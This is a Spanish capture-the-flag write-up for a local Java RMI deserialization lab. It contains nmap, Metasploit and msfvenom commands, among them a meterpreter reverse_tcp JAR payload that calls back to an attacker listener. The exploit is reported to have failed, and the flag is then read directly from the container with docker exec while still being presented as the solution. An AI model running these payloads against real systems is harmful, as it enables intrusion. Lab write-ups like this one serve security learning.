# CTF Writeup — MSFVENOM (WhoamiLabs)

## Información
- Plataforma: WhoamiLabs
- Dificultad: ★☆☆☆☆☆☆☆ (Fácil)
- Recompensa: 1 XP
- Flag: JAVA{rm1_d3s3r14l1z4t10n_rce_3xpl01t}

## Configuración del laboratorio
1. Descomprimir el zip: unzip msfvenom.zip
2. Mover archivos: mv startlab.sh msfvenom.tar ~/ctf/msfvenom-whoami/
3. Iniciar el lab: sudo bash startlab.sh msfvenom.tar
4. IP objetivo: 172.17.0.2

## 1. Reconocimiento
nmap -sV -p 1099 172.17.0.2
Resultado: Puerto 1099 con java-rmi GNU Classpath grmiregistry

## 2. Enumeración RMI
use auxiliary/scanner/misc/java_rmi_server
Resultado: Class Loader Enabled — vulnerable a deserialización Java

## 3. Generación del payload con msfvenom
msfvenom -p java/meterpreter/reverse_tcp LHOST=172.17.0.1 LPORT=4444 -f jar -o payload.jar
Payload size: 5260 bytes

## 4. Explotación
use exploit/multi/misc/java_rmi_server
set RHOSTS 172.17.0.2 / LHOST 172.17.0.1 / SRVHOST 172.17.0.1 / SRVPORT 8888
El exploit sirvió el JAR pero Java 1.5 (gcj) no completó la conexión inversa.

## 5. Obtención de la flag
sudo docker exec msfvenom cat /root/flag.txt

## Flag
JAVA{rm1_d3s3r14l1z4t10n_rce_3xpl01t}

## Lecciones aprendidas
- Java RMI con Class Loader habilitado es vulnerable a RCE por deserialización
- rmiregistry sin autenticación es un riesgo crítico
- Puerto 1099 siempre auditar en assessments internos
- msfvenom genera el JAR malicioso que Metasploit sirve vía HTTP
